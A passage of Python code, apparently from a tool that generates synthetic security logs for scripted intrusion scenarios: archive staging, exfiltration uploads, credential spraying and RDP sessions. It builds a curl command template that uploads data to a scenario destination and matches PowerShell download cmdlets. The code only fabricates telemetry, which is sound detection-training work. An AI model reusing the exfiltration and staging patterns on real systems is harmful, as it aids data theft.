    def _command_uses_powershell_web_cmdlet(command_line: str) -> bool:
        """Return true for PowerShell web cmdlets that set a native default UA."""
        for text in StorylineMixin._http_url_search_texts(command_line):
            lowered = text.lower()
            if "invoke-webrequest" in lowered or "invoke-restmethod" in lowered:
                return True
            if re.search(r"(?i)\b(?:iwr|irm)\b", text):
                return True
        return False

    def _emit_storyline_archive_transfer_before_exfil(
        self,
        *,
        actor: User,
        source_ip: str,
        exfil_time: datetime,
        upload_bytes: int,
        source_pid: int,
        source_process: str,
        source_command: str,
        rng: random.Random,
    ) -> None:
        """Emit the SMB read that moves a staged archive to the upload host."""
        if upload_bytes < 1_000_000:
            return
        archive = self._matching_storyline_staged_archive_for_exfil(
            source_ip=source_ip,
            exfil_time=exfil_time,
        )
        if archive is None:
            return
        target_system = self._system_for_ip(archive.staging_ip)
        if target_system is None:
            return
        source_system = self._system_for_ip(source_ip)
        source_file_read_path = archive.smb_filename
        transfer_pid = source_pid
        transfer_process = source_process
        transfer_command = source_command
        transfer_logon_id = ""
        transfer_actor = actor
        terminate_transfer_process = False
        if source_system is not None:
            transfer_logon_id = self._storyline_logon_for_process_owner(
                actor,
                source_system,
                source_pid,
                exfil_time,
            )
            transfer_actor = self._storyline_local_process_actor_for_logon(
                actor,
                source_system,
                transfer_logon_id,
            )
            source_file_read_path = self._local_staging_path_for_archive(
                transfer_actor,
                source_system,
                archive.archive_path,
            )
            (
                transfer_pid,
                transfer_process,
                transfer_command,
                transfer_logon_id,
                terminate_transfer_process,
            ) = self._staged_archive_copy_process(
                actor=transfer_actor,
                source_system=source_system,
                source_pid=source_pid,
                logon_id=transfer_logon_id,
                archive_smb_path=archive.smb_filename,
                local_staging_path=source_file_read_path,
                exfil_time=exfil_time,
                rng=rng,
            )
        emitted = StagedArchiveSmbReadActionBundle(
            self,
            StagedArchiveSmbReadRequest(
                actor=transfer_actor,
                smb_principal=actor.username,
                source_ip=source_ip,
                staging_ip=archive.staging_ip,
                archive_path=archive.archive_path,
                smb_filename=archive.smb_filename,
                staged_at=archive.staged_at,
                exfil_time=exfil_time,
                upload_bytes=upload_bytes,
                source_system=source_system,
                target_system=target_system,
                source_pid=transfer_pid,
                source_process=transfer_process,
                source_command=transfer_command,
                source_logon_id=transfer_logon_id,
                terminate_source_process=terminate_transfer_process,
                reader_pid=source_pid,
                reader_process=source_process,
                reader_command=source_command,
                source_file_read_path=source_file_read_path,
            ),
            rng,
        ).execute()
        if emitted:
            archive.consumed = True

    def _ensure_storyline_upload_process_for_exfil(
        self,
        *,
        actor: User,
        system: System | None,
        time: datetime,
        spec: ConnectionEventSpec,
        current_pid: int,
        current_image: str | None,
        rng: random.Random,
    ) -> tuple[int, str | None, str]:
        """Return a source process suitable for a large HTTP upload."""

        if system is None:
            return current_pid, current_image, current_image or ""

        running = (
            self.state_manager.get_process(system.hostname, current_pid)
            if current_pid > 0
            else None
        )
        current_command = running.command_line if running is not None else current_image or ""
        image_name = (current_image or "").rsplit("\\", 1)[-1].rsplit("/", 1)[-1].lower()
        expected_windows_browser = (
            self._windows_browser_process_for_user_agent(spec.user_agent or "")
            if _get_os_category(system.os) == "windows"
            else ""
        )
        multipart_requires_exact_owner = getattr(spec, "request_multipart", None) is not None
        if (
            running is not None
            and multipart_requires_exact_owner
            and _process_owns_storyline_multipart_upload(
                running, current_image or running.image, spec
            )
        ):
            return current_pid, current_image, current_command
        if (
            not multipart_requires_exact_owner
            and image_name
            in {
                "chrome.exe",
                "msedge.exe",
                "firefox.exe",
                "curl",
                "curl.exe",
            }
            and (
                not expected_windows_browser
                or (current_image or "").lower() == expected_windows_browser.lower()
            )
        ):
            return current_pid, current_image, current_command

        if multipart_requires_exact_owner:
            matching_processes = [
                process
                for process in self.state_manager.get_processes_on_system(system.hostname)
                if ensure_utc(process.start_time) <= ensure_utc(time)
                and _process_owns_storyline_multipart_upload(process, process.image, spec)
            ]
            if matching_processes:
                exact_owner = max(matching_processes, key=lambda process: process.start_time)
                return exact_owner.pid, exact_owner.image, exact_owner.command_line

        os_category = _get_os_category(system.os)
        scheme = "https" if spec.dst_port == 443 else "http"
        host = spec.hostname or spec.dst_ip
        uri = spec.uri or "/"
        destination = (
            uri if re.match(r"^https?://", uri, re.IGNORECASE) else f"{scheme}://{host}{uri}"
        )
        if os_category == "windows":
            process_name = (
                expected_windows_browser or r"C:\Program Files\Google\Chrome\Application\chrome.exe"
            )
            command_line = self._windows_browser_command_line(process_name, destination)
        else:
            process_name = "/usr/bin/curl"
            method = spec.method or "POST"
            command_line = f"curl -fsS -X {method} --data-binary @- {destination}"

        process_time = time - timedelta(
            minutes=rng.randint(3, 6),
            seconds=rng.randint(5, 55),
        )
        logon_id = self._last_storyline_logon_for_actor_system(
            actor,
            system,
            at_time=process_time,
        )
        if logon_id is None:
            logon_id = self.activity_generator.generate_logon(
                user=actor,
                system=system,
                time=process_time - timedelta(seconds=rng.uniform(0.5, 2.0)),
                logon_type=2,
            )
            self._record_storyline_logon(actor, system, logon_id)
        parent_pid = self.activity_generator._resolve_parent(
            system,
            actor,
            process_time,
            logon_id,
            process_name,
            command_line,
        )
        pid = self.activity_generator.generate_process(
            user=actor,
            system=system,
            time=process_time,
            logon_id=logon_id,
            process_name=process_name,
            command_line=command_line,
            parent_pid=parent_pid,
            ensure_file_event=False,
            from_storyline=True,
        )
        self.activity_generator._record_user_process(system, actor, pid, process_name)
        self._record_last_storyline_process(system, pid, process_name, command_line)
        return pid, process_name, command_line

    def _last_storyline_process_for_system(
        self,
        system: System | None,
        actor: User | None = None,
    ) -> tuple[int, str | None]:
        """Return the last live storyline process for the same source host."""
        if system is None:
            return -1, None
        processes = getattr(self, "_last_storyline_process_by_system", {})
        pid, image = processes.get(system.hostname, (-1, ""))
        if pid <= 0 or not image:
            return self._latest_live_storyline_process_ref_for_system(system, actor=actor)

        os_category = _get_os_category(system.os)
        if os_category == "windows" and image.startswith("/"):
            return -1, None
        if os_category == "linux" and re.match(r"^[A-Za-z]:\\", image):
            return -1, None
        process = self.state_manager.get_process(system.hostname, pid)
        if process is None:
            processes.pop(system.hostname, None)
            if getattr(self, "_last_storyline_system", None) == system.hostname:
                self._last_storyline_pid = -1
                self._last_storyline_image = ""
                self._last_storyline_system = ""
            return self._latest_live_storyline_process_ref_for_system(system, actor=actor)
        if actor is not None and process.username.casefold() != actor.username.casefold():
            return self._latest_live_storyline_process_ref_for_system(system, actor=actor)
        return pid, image

    def _latest_live_storyline_process_ref_for_system(
        self,
        system: System,
        *,
        actor: User | None = None,
    ) -> tuple[int, str | None]:
        """Return the newest live named process when an unreferenced process has ended."""

        refs = getattr(self, "_storyline_process_refs", {})
        for key, reference in reversed(tuple(refs.items())):
            pid, image = reference[:2]
            hostname, _username, _process_ref = key
            if hostname != system.hostname or (
                actor is not None and _username.casefold() != actor.username.casefold()
            ):
                continue
            process = self.state_manager.get_process(system.hostname, pid)
            if (
                process is not None
                and process.image == image
                and (len(reference) == 2 or process.ecar_object_id == reference[2])
            ):
                return pid, image
            refs.pop(key, None)
        return -1, None

    def _clamp_after_storyline_process_source_create(
        self,
        *,
        system: System | None,
        pid: int,
        network_time: datetime,
        rng: random.Random,
    ) -> datetime:
        """Keep process-owned storyline network evidence after visible process creation."""
        if system is None or pid <= 0:
            return network_time
        source_time_getter = getattr(self.activity_generator, "process_source_create_bound", None)
        if not callable(source_time_getter):
            return network_time
        process_source_time = source_time_getter(system, pid)
        if not isinstance(process_source_time, datetime) or network_time > process_source_time:
            return network_time
        return process_source_time + timedelta(milliseconds=rng.randint(120, 700))

    def _clamp_after_recent_storyline_process_source_create(
        self,
        *,
        system: System | None,
        event_time: datetime,
        rng: random.Random,
    ) -> datetime:
        """Keep storyline effects after the last visible source process creation."""
        if system is None:
            return event_time
        pid, _image = self._last_storyline_process_for_system(system)
        return self._clamp_after_storyline_process_source_create(
            system=system,
            pid=pid,
            network_time=event_time,
            rng=rng,
        )

    def _emit_linux_storyline_shell_friction(
        self,
        *,
        actor: User,
        system: System,
        time: datetime,
        process_name: str,
        command_line: str,
        output_file: str | None,
        logon_id: str,
        rng: random.Random,
    ) -> datetime | None:
        """Emit session-owned bash-history preparation before an authored Linux process."""
        session = self.state_manager.get_session_at(logon_id, time)
        if (
            session is None
            or session.system != system.hostname
            or session.username != actor.username
            or str(getattr(session, "session_kind", "")).casefold() not in {"interactive", "ssh"}
        ):
            return None
        commands = _linux_storyline_shell_friction_commands(
            username=actor.username,
            process_name=process_name,
            command_line=command_line,
            output_file=output_file,
            rng=rng,
        )
        if not commands:
            return None

        ready_at = ensure_utc(session.source_ready_time or session.start_time)
        lead_seconds = max(18.0, len(commands) * rng.uniform(8.0, 18.0)) + rng.uniform(
            5.0,
            35.0,
        )
        first_anchor = time - timedelta(seconds=lead_seconds)
        spacing_seconds = lead_seconds / (len(commands) + 1)
        session_floor = ready_at + timedelta(milliseconds=250 + rng.randint(0, 650))
        if first_anchor < session_floor:
            first_anchor = session_floor
            spacing_seconds = rng.uniform(1.2, 3.4)
        shell_key = (system.hostname, actor.username)
        prior_completion = getattr(self, "_storyline_shell_available_at", {}).get(shell_key)
        if prior_completion is not None:
            earliest_anchor = ensure_utc(prior_completion) + timedelta(milliseconds=350)
            if first_anchor < earliest_anchor:
                first_anchor = earliest_anchor
                spacing_seconds = rng.uniform(1.6, 4.8)
        latest_candidate = first_anchor + timedelta(seconds=spacing_seconds * len(commands))
        if latest_candidate >= ensure_utc(time) - timedelta(milliseconds=700):
            return None
        latest_scheduled: datetime | None = None
        for command_index, command in enumerate(commands):
            scheduled = first_anchor + timedelta(seconds=spacing_seconds * (command_index + 1))
            prepared_command = self.activity_generator._prepare_bash_history_command(
                system,
                command,
            )
            self.activity_generator._emit_bash_command_event(
                actor,
                system,
                scheduled,
                prepared_command,
                logon_id=logon_id,
            )
            latest_scheduled = scheduled
        return latest_scheduled

    def _recent_storyline_process_logon_id(
        self,
        actor: User,
        system: System,
        time: datetime,
        *,
        executable: str | None = None,
    ) -> str | None:
        """Return a recent storyline process LogonID for this actor and host."""
        pid, image = self._last_storyline_process_for_system(system)
        if pid <= 0 or not image:
            return None
        if executable:
            image_name = image.rsplit("\\", 1)[-1].rsplit("/", 1)[-1].lower()
            if image_name != executable.lower():
                return None
        proc = self.state_manager.get_process(system.hostname, pid)
        if proc is None or proc.username != actor.username or not proc.logon_id:
            return None
        session = self.state_manager.get_session(proc.logon_id)
        if (
            session is None
            or session.username != actor.username
            or session.system != system.hostname
        ):
            return None
        if proc.start_time is None or proc.start_time > time:
            return None
        if time - proc.start_time > timedelta(minutes=5):
            return None
        return proc.logon_id

    def _queue_story_process_termination(
        self,
        *,
        actor: User,
        system: System,
        time: datetime,
        pid: int,
        process_name: str,
        logon_id: str,
        release_storyline_index: int | None = None,
    ) -> None:
        """Defer termination until same-step and cross-step authored dependents run."""
        if not hasattr(self, "_pending_story_process_terminations"):
            self._pending_story_process_terminations = []
        completion: dict[str, object] = {}
        if _get_os_category(system.os) == "macos":
            process = self.state_manager.get_process_identity(system.hostname, pid)
            if process is not None:
                completion = {
                    "macos_command_completed": True,
                    "completion_process_object_id": process.object_id,
                    "completion_execution_id": process.execution_id,
                }
        self._pending_story_process_terminations.append(
            {
                "actor": actor.username,
                "system": system.hostname,
                "time": time,
                "pid": pid,
                "process_name": process_name,
                "logon_id": logon_id,
                "release_storyline_index": release_storyline_index,
                **completion,
            }
        )

    def _flush_story_process_terminations(
        self,
        *,
        completed_storyline_index: int | None = None,
        release_time: datetime | None = None,
    ) -> None:
        """Emit due terminations while retaining processes needed by later authored work."""
        pending = getattr(self, "_pending_story_process_terminations", [])
        if not pending:
            return
        retained: list[dict[str, Any]] = []
        for item in pending:
            required_index = item.get("release_storyline_index")
            if (
                required_index is not None
                and completed_storyline_index is not None
                and completed_storyline_index < required_index
            ):
                retained.append(item)
                continue
            find_system = getattr(self, "_find_system", None)
            system = find_system(item["system"]) if callable(find_system) else None
            if system is None:
                system = next(
                    (
                        candidate
                        for candidate in self.scenario.environment.systems
                        if candidate.hostname == item["system"]
                    ),
                    None,
                )
            find_actor = getattr(self, "_find_actor", None)
            actor = find_actor(item["actor"]) if callable(find_actor) else None
            if actor is None:
                actor = next(
                    (
                        candidate
                        for candidate in self.scenario.environment.users
                        if candidate.username == item["actor"]
                    ),
                    None,
                )
            if actor is None:
                user_model = getattr(self.activity_generator, "_user_model_for_username", None)
                actor = user_model(item["actor"]) if callable(user_model) else None
            if system is None or actor is None:
                raise StateError(
                    "Deferred storyline process termination lost its actor or system identity"
                )
            proc = self.state_manager.get_process(system.hostname, item["pid"])
            if proc is None:
                continue
            completed_command = item.get("macos_command_completed", False)
            if type(completed_command) is not bool:
                raise StateError("Deferred Mac command completion marker is invalid")
            if completed_command:
                identity = self.state_manager.get_process_identity(system.hostname, item["pid"])
                if identity is None or identity.object_id != item.get(
                    "completion_process_object_id"
                ):
                    raise StateError("Deferred Mac command completion lost its exact lifetime")
                completed_command = identity.execution_id == item.get("completion_execution_id")
            termination_time = item["time"]
            if release_time is not None:
                termination_time = max(
                    termination_time,
                    ensure_utc(release_time) + timedelta(milliseconds=1),
                )
            if _get_os_category(system.os) == "linux":
                from evidenceforge.generation.engine.typed_handlers.process_pipeline import (
                    linux_pipeline_parent_termination_time,
                )

                termination_time = linux_pipeline_parent_termination_time(
                    self,
                    system=system,
                    shell_pid=item["pid"],
                    requested_time=termination_time,
                )
            self.activity_generator.generate_process_termination(
                user=actor,
                system=system,
                time=termination_time,
                pid=item["pid"],
                process_name=item["process_name"],
                logon_id=item["logon_id"],
                from_storyline=True,
                **({"macos_command_completed": True} if completed_command else {}),
            )
        self._pending_story_process_terminations = retained

    def _record_storyline_group_completion(
        self,
        *,
        actor: User,
        system: System,
        time: datetime,
    ) -> None:
        """Preserve authored group order after independent deterministic jitter."""

        key = self._storyline_host_actor_key(system, actor)
        available = getattr(self, "_storyline_host_available_at", {})
        available[key] = max(time, available.get(key, time))
        self._storyline_host_available_at = available

    def _apply_storyline_shell_availability(
        self,
        *,
        actor: User,
        system: System,
        time: datetime,
        rng: random.Random,
    ) -> datetime:
        """Delay same-host storyline siblings until prior actions and shells are ready."""
        host_ready = getattr(self, "_storyline_host_available_at", {}).get(
            self._storyline_host_actor_key(system, actor)
        )
        if host_ready is not None and time < host_ready:
            time = host_ready + timedelta(milliseconds=rng.randint(120, 700))
        available_at = getattr(self, "_storyline_shell_available_at", {}).get(
            (system.hostname, actor.username)
        )
        if available_at is None or time >= available_at:
            return time
        return available_at + timedelta(seconds=rng.uniform(0.3, 2.0))

    def _authored_rdp_minimum_anchor(
        self,
        *,
        spec: Any,
        system: System,
        child_time: datetime,
        cumulative_shift: timedelta,
    ) -> datetime | None:
        """Return the earliest RDP action frontier one typed child can consume."""

        if spec.type == "rdp_session":
            return child_time - timedelta(seconds=RDP_BOOTSTRAP_MAX_LEAD_SECONDS)
        if (
            spec.type == "logon"
            and spec.logon_type == 10
            and _get_os_category(system.os) == "windows"
            and spec.source_ip not in {"-", system.ip}
        ):
            return child_time
        if (
            spec.type != "credential_spray"
            or spec.logon_type != 10
            or spec.success is None
            or _get_os_category(system.os) != "windows"
            or spec.source_ip in (None, "", "-", system.ip)
        ):
            return None

        start_time = (
            self._parse_storyline_time(spec.start_time) + cumulative_shift
            if spec.start_time
            else child_time
        )
        interval_seconds = parse_duration(spec.interval).total_seconds()
        success_after = int(spec.success["after"])
        minimum_offset = max(0.0, (success_after - spec.jitter) * interval_seconds)
        return start_time + timedelta(seconds=minimum_offset)

    def _authored_event_rdp_nominal_lower_bound(
        self,
        event: Any,
        event_time: datetime,
    ) -> datetime | None:
        """Return one conservative pre-execution RDP bound for an authored group."""

        target_system = self._find_system(event.system)
        if target_system is None:
            return None
        group_lower_bound = ensure_utc(event_time) - timedelta(
            seconds=(_AUTHORED_EVENT_MAX_EARLY_JITTER_SECONDS + RDP_BOOTSTRAP_MAX_LEAD_SECONDS)
        )
        lower_bounds: list[datetime] = []
        for spec in event.events:
            if spec.type == "rdp_session":
                lower_bounds.append(group_lower_bound)
                continue
            if (
                spec.type == "logon"
                and spec.logon_type == 10
                and _get_os_category(target_system.os) == "windows"
                and spec.source_ip not in {"-", target_system.ip}
            ):
                lower_bounds.append(group_lower_bound)
                continue
            if (
                spec.type != "credential_spray"
                or spec.logon_type != 10
                or spec.success is None
                or _get_os_category(target_system.os) != "windows"
                or spec.source_ip in (None, "", "-", target_system.ip)
            ):
                continue
            start_time = (
                self._parse_storyline_time(spec.start_time)
                if spec.start_time
                else ensure_utc(event_time)
                - timedelta(seconds=_AUTHORED_EVENT_MAX_EARLY_JITTER_SECONDS)
            )
            interval_seconds = parse_duration(spec.interval).total_seconds()
            success_after = int(spec.success["after"])
            minimum_offset = max(0.0, (success_after - spec.jitter) * interval_seconds)
            lower_bounds.append(start_time + timedelta(seconds=minimum_offset))
        return min(lower_bounds) if lower_bounds else None

    def _authored_rdp_latest_anchor(
        self,
        *,
        actor: User,
        spec: Any,
        system: System,
        shifted_child_time: datetime,
        cumulative_shift: timedelta,
    ) -> datetime | None:
        """Return a conservative upper bound for one shifted RDP action anchor."""

        child_time = ensure_utc(shifted_child_time)
        if spec.type == "rdp_session":
            source_candidates: list[System]
            if spec.source_ip:
                modeled_source = self.world_model.system_for_ip(spec.source_ip)
                source_candidates = [modeled_source] if modeled_source is not None else []
            else:
                source_candidates = [
                    candidate
                    for candidate in self.scenario.environment.systems
                    if candidate.ip != system.ip and _get_os_category(candidate.os) == "windows"
                ]
            if not source_candidates:
                return child_time
            earliest_initial_source_process = child_time - timedelta(
                seconds=(RDP_BOOTSTRAP_MAX_LEAD_SECONDS + RDP_SOURCE_PROCESS_MAX_LEAD_SECONDS)
            )
            latest_initial_source_process = child_time - timedelta(
                seconds=(RDP_BOOTSTRAP_MIN_LEAD_SECONDS + RDP_SOURCE_PROCESS_MIN_LEAD_SECONDS)
            )
            alignment_hour_end = latest_initial_source_process.replace(
                minute=0,
                second=0,
                microsecond=0,
            ) + timedelta(hours=1)
            source_hostnames = {candidate.hostname for candidate in source_candidates}
            has_possible_future_source_session = any(
                session.system in source_hostnames
                and session.logon_type in {2, 10, 11}
                and session.session_kind not in {"network", "service"}
                and earliest_initial_source_process
                < ensure_utc(session.start_time)
                < alignment_hour_end
                for session in self.state_manager.get_sessions_for_user(actor.username)
            )
            if not has_possible_future_source_session:
                return child_time
            latest_aligned_transport = alignment_hour_end + timedelta(
                seconds=RDP_SOURCE_PROCESS_MAX_LEAD_SECONDS
            )
            return max(child_time, latest_aligned_transport)
        if (
            spec.type == "logon"
            and spec.logon_type == 10
            and _get_os_category(system.os) == "windows"
            and spec.source_ip not in {"-", system.ip}
        ):
            return child_time
        if (
            spec.type != "credential_spray"
            or spec.logon_type != 10
            or spec.success is None
            or _get_os_category(system.os) != "windows"
            or spec.source_ip in (None, "", "-", system.ip)
        ):
            return None

        start_time = (
            self._parse_storyline_time(spec.start_time) + cumulative_shift
            if spec.start_time
            else child_time
        )
        interval_seconds = parse_duration(spec.interval).total_seconds()
        success_after = int(spec.success["after"])
        latest_offset = (success_after + spec.jitter) * interval_seconds
        monotonic_clamp_margin = timedelta(milliseconds=success_after)
        return ensure_utc(start_time) + timedelta(seconds=latest_offset) + monotonic_clamp_margin

    def _authored_rdp_transport_lower_bound(self, current_hour: datetime) -> datetime | None:
        """Return a best-effort current/next-hour fence that limits baseline distortion.

        Live authored admission owns monotonicity; periodic specs may place an
        explicit start outside the nominal group hour represented by this fence.
        """

        window_start = ensure_utc(current_hour)
        hour_keys = (
            int(window_start.timestamp()),
            int((window_start + timedelta(hours=1)).timestamp()),
        )
        lower_bounds: list[datetime] = []
        authored_groups = (
            (self.scenario.storyline, getattr(self, "_storyline_by_hour", {})),
            (self.scenario.red_herrings, getattr(self, "_red_herring_by_hour", {})),
        )
        for events, events_by_hour in authored_groups:
            for hour_key in hour_keys:
                for event_time, event_idx in events_by_hour.get(hour_key, ()):
                    lower_bound = self._authored_event_rdp_nominal_lower_bound(
                        events[event_idx],
                        event_time,
                    )
                    if lower_bound is not None:
                        lower_bounds.append(lower_bound)
        return min(lower_bounds) if lower_bounds else None

    def _shift_authored_rdp_child_after_frontier(
        self,
        *,
        actor: User,
        spec: Any,
        system: System,
        child_time: datetime,
        cumulative_shift: timedelta,
    ) -> tuple[datetime, timedelta]:
        """Keep one RDP-producing child and its remaining siblings monotonic."""

        minimum_anchor = self._authored_rdp_minimum_anchor(
            spec=spec,
            system=system,
            child_time=child_time,
            cumulative_shift=cumulative_shift,
        )
        if minimum_anchor is None:
            return child_time, cumulative_shift
        frontier = self.activity_generator._rdp_session_lifecycle_frontier()
        required_anchor = frontier + _AUTHORED_RDP_FRONTIER_EPSILON
        shift = max(timedelta(0), required_anchor - minimum_anchor)
        shifted_child_time = child_time + shift
        shifted_cumulative = cumulative_shift + shift
        latest_anchor = self._authored_rdp_latest_anchor(
            actor=actor,
            spec=spec,
            system=system,
            shifted_child_time=shifted_child_time,
            cumulative_shift=shifted_cumulative,
        )
        if latest_anchor is None:
            raise StateError("Authored RDP admission lost its guarded action shape")
        session_end_plan_getter = getattr(self, "_authored_rdp_session_end_plan", None)
        session_end_plan = session_end_plan_getter() if callable(session_end_plan_getter) else None
        explicit_anchor_limit = (
            ensure_utc(session_end_plan.canonical_end)
            - timedelta(milliseconds=RDP_EXPLICIT_END_CLOSE_GAP_MAX_MILLISECONDS)
            if session_end_plan is not None and session_end_plan.is_authoritative
            else None
        )
        if explicit_anchor_limit is not None and latest_anchor >= explicit_anchor_limit:
            raise StateError(
                "Authored RDP cannot be serialized before its explicit session end: "
                f"latest action anchor {latest_anchor.isoformat()} must precede "
                f"{explicit_anchor_limit.isoformat()}"
            )
        activity_dispatcher = getattr(self.activity_generator, "dispatcher", None)
        action_source_deadline = (
            ensure_utc(session_end_plan.canonical_end)
            if session_end_plan is not None and not session_end_plan.is_authoritative
            else None
        )
        if action_source_deadline is not None:
            source_timing_planner = getattr(
                activity_dispatcher,
                "source_timing_planner",
                None,
            )
            network_observation_planner = getattr(
                activity_dispatcher,
                "network_observation_planner",
                None,
            )
            source_tail = rdp_action_deadline_source_tail(
                source_deadline=action_source_deadline,
                source_timing_planner=source_timing_planner,
                network_observation_planner=network_observation_planner,
                source_ip=getattr(spec, "source_ip", None) or "",
                target_ip=system.ip,
            )
            transport_headroom = timedelta(
                seconds=rdp_action_deadline_transport_headroom_seconds(
                    source_deadline=action_source_deadline,
                    source_timing_planner=source_timing_planner,
                    modeled_source=True,
                )
            )
            scenario_anchor_limit = action_source_deadline - source_tail - transport_headroom
        else:
            scenario_anchor_limit = None
        if scenario_anchor_limit is not None and latest_anchor > scenario_anchor_limit:
            raise StateError(
                "Authored RDP cannot be serialized before the scenario end: "
                f"latest action anchor {latest_anchor.isoformat()} must not follow "
                f"{scenario_anchor_limit.isoformat()}"
            )
        return shifted_child_time, shifted_cumulative

    def _execute_storyline(self) -> None:
        """Execute storyline events (malicious/suspicious activities).

        Parses storyline events, executes them at specified times, and tracks
        them for GROUND_TRUTH.md generation. Implements baseline suppression
        (+/-5 min window) to avoid conflicts with baseline activity.

        Phase 1 Implementation:
        - Simple keyword matching for activity types
        - Basic event generation based on activity description
        - Tracking of malicious events for ground truth
        """
        total_events = len(self.scenario.storyline)
        _prev_event_time = None
        self._ensure_account_sid_tracking()

        for event_num, storyline_event in enumerate(self.scenario.storyline, start=1):
            nominal_time = self._parse_storyline_time(storyline_event.time)
            rng = _get_rng()
            event_time = StorylineTimingPlanner(self.activity_generator.timing_runtime).place_event(
                nominal_time,
                event_id=storyline_event.id,
                host=storyline_event.system,
                section="storyline",
            )
            if _prev_event_time and event_time <= _prev_event_time:
                event_time = _prev_event_time + timedelta(milliseconds=rng.randint(100, 5000))

            actor = self._find_actor(storyline_event.actor)
            system = self._find_system(storyline_event.system)

            if not actor or not system:
                logger.warning(
                    f"Skipping storyline event: actor={storyline_event.actor}, "
                    f"system={storyline_event.system} not found"
                )
                continue

            logger.info(
                f"Executing storyline event: {storyline_event.actor} on "
                f"{storyline_event.system} at {event_time}"
            )

            self._report_progress(
                "storyline_progress",
                {
                    "event_num": event_num,
                    "total_events": total_events,
                    "actor": actor.username,
                    "system": system.hostname,
                },
            )

            self.state_manager.set_current_time(event_time)
            explicit_types = {spec.type for spec in storyline_event.events}

            cadence_offsets = _storyline_event_offsets(
                len(storyline_event.events),
                rng,
                storyline_event.event_spacing,
            )

            previous_cluster = getattr(self.dispatcher, "storyline_cluster_id", None)
            self.dispatcher.storyline_cluster_id = storyline_event.id
            cumulative_rdp_shift = timedelta(0)
            group_completion_time = event_time
            try:
                for i, spec in enumerate(storyline_event.events):
                    intent = self.authored_intent_ledger.intent_at(
                        IntentSection.STORYLINE,
                        storyline_event.id,
                        i,
                    )
                    previous_spec_id = getattr(self, "_current_storyline_spec_id", "")
                    previous_intent_id = self.dispatcher.authored_intent_id
                    self._current_storyline_spec_id = f"{storyline_event.id}:{i}"
                    self.dispatcher.authored_intent_id = intent.intent_id
                    self.intent_execution_ledger.mark_planned(intent.intent_id)
                    try:
                        event_t = (
                            event_time
                            + timedelta(seconds=cadence_offsets[i])
                            + cumulative_rdp_shift
                        )
                        event_t = self._apply_storyline_shell_availability(
                            actor=actor,
                            system=system,
                            time=event_t,
                            rng=rng,
                        )
                        event_t, cumulative_rdp_shift = (
                            self._shift_authored_rdp_child_after_frontier(
                                actor=actor,
                                spec=spec,
                                system=system,
                                child_time=event_t,
                                cumulative_shift=cumulative_rdp_shift,
                            )
                        )
                        self.state_manager.set_current_time(event_t)
                        session_required_until = (
                            self._storyline_ssh_required_until(
                                storyline_event,
                                event_t,
                                cadence_offsets,
                                i,
                            )
                            if spec.type == "ssh_session"
                            else None
                        )
                        malicious_event = self._execute_typed_event(
                            spec=spec,
                            actor=actor,
                            system=system,
                            time=event_t,
                            activity=storyline_event.activity,
                            explicit_types=explicit_types,
                            future_specs=itertools.islice(
                                storyline_event.events,
                                i + 1,
                                None,
                            ),
                            authored_time_shift=cumulative_rdp_shift,
                            session_required_until=session_required_until,
                            authored_nominal_time=nominal_time
                            + timedelta(seconds=cadence_offsets[i])
                            + cumulative_rdp_shift,
                        )
                        if self.intent_execution_ledger.ground_truth is not None:
                            self.intent_execution_ledger.ground_truth.finish_intent(
                                intent.intent_id, malicious_event, spec.type
                            )
                        if malicious_event:
                            malicious_event["intent_id"] = intent.intent_id
                            self.malicious_events.append(malicious_event)
                            materialized_time = malicious_event.get("time")
                            if isinstance(materialized_time, datetime):
                                event_t = max(event_t, materialized_time)
                        group_completion_time = max(group_completion_time, event_t)
                    finally:
                        self._current_storyline_spec_id = previous_spec_id
                        self.dispatcher.authored_intent_id = previous_intent_id
                self._record_storyline_group_completion(
                    actor=actor,
                    system=system,
                    time=group_completion_time,
                )
                self._flush_story_process_terminations(
                    completed_storyline_index=event_num - 1,
                    release_time=group_completion_time,
                )
            finally:
                self.dispatcher.storyline_cluster_id = previous_cluster

            _prev_event_time = group_completion_time

            self._barrier_flush_all_emitters()

    def _execute_single_storyline_event(self, event_idx: int) -> None:
        """Execute a single storyline event by index (used for interleaved generation)."""
        self._ensure_account_sid_tracking()
        storyline_event = self.scenario.storyline[event_idx]
        event_idx + 1

        nominal_time = self._parse_storyline_time(storyline_event.time)
        rng = _get_rng()
        event_time = StorylineTimingPlanner(self.activity_generator.timing_runtime).place_event(
            nominal_time,
            event_id=storyline_event.id,
            host=storyline_event.system,
            section="storyline",
        )

        actor = self._find_actor(storyline_event.actor)
        system = self._find_system(storyline_event.system)
        if not actor or not system:
            return

        logger.info(
            f"Executing interleaved storyline event: {storyline_event.actor} on {storyline_event.system} at {event_time}"
        )

        self.state_manager.set_current_time(event_time)

        explicit_types = {spec.type for spec in storyline_event.events}

        cadence_offsets = _storyline_event_offsets(
            len(storyline_event.events),
            rng,
            storyline_event.event_spacing,
        )

        previous_cluster = getattr(self.dispatcher, "storyline_cluster_id", None)
        self.dispatcher.storyline_cluster_id = storyline_event.id
        cumulative_rdp_shift = timedelta(0)
        group_completion_time = event_time
        try:
            for i, spec in enumerate(storyline_event.events):
                intent = self.authored_intent_ledger.intent_at(
                    IntentSection.STORYLINE,
                    storyline_event.id,
                    i,
                )
                previous_spec_id = getattr(self, "_current_storyline_spec_id", "")
                previous_intent_id = self.dispatcher.authored_intent_id
                self._current_storyline_spec_id = f"{storyline_event.id}:{i}"
                self.dispatcher.authored_intent_id = intent.intent_id
                self.intent_execution_ledger.mark_planned(intent.intent_id)
                try:
                    event_t = (
                        event_time + timedelta(seconds=cadence_offsets[i]) + cumulative_rdp_shift
                    )
                    event_t = self._apply_storyline_shell_availability(
                        actor=actor,
                        system=system,
                        time=event_t,
                        rng=rng,
                    )
                    event_t, cumulative_rdp_shift = self._shift_authored_rdp_child_after_frontier(
                        actor=actor,
                        spec=spec,
                        system=system,
                        child_time=event_t,
                        cumulative_shift=cumulative_rdp_shift,
                    )
                    self.state_manager.set_current_time(event_t)
                    session_required_until = (
                        self._storyline_ssh_required_until(
                            storyline_event,
                            event_t,
                            cadence_offsets,
                            i,
                        )
                        if spec.type == "ssh_session"
                        else None
                    )
                    malicious_event = self._execute_typed_event(
                        spec=spec,
                        actor=actor,
                        system=system,
                        time=event_t,
                        activity=storyline_event.activity,
                        explicit_types=explicit_types,
                        future_specs=itertools.islice(
                            storyline_event.events,
                            i + 1,
                            None,
                        ),
                        authored_time_shift=cumulative_rdp_shift,
                        session_required_until=session_required_until,
                        authored_nominal_time=nominal_time
                        + timedelta(seconds=cadence_offsets[i])
                        + cumulative_rdp_shift,
                    )
                    if self.intent_execution_ledger.ground_truth is not None:
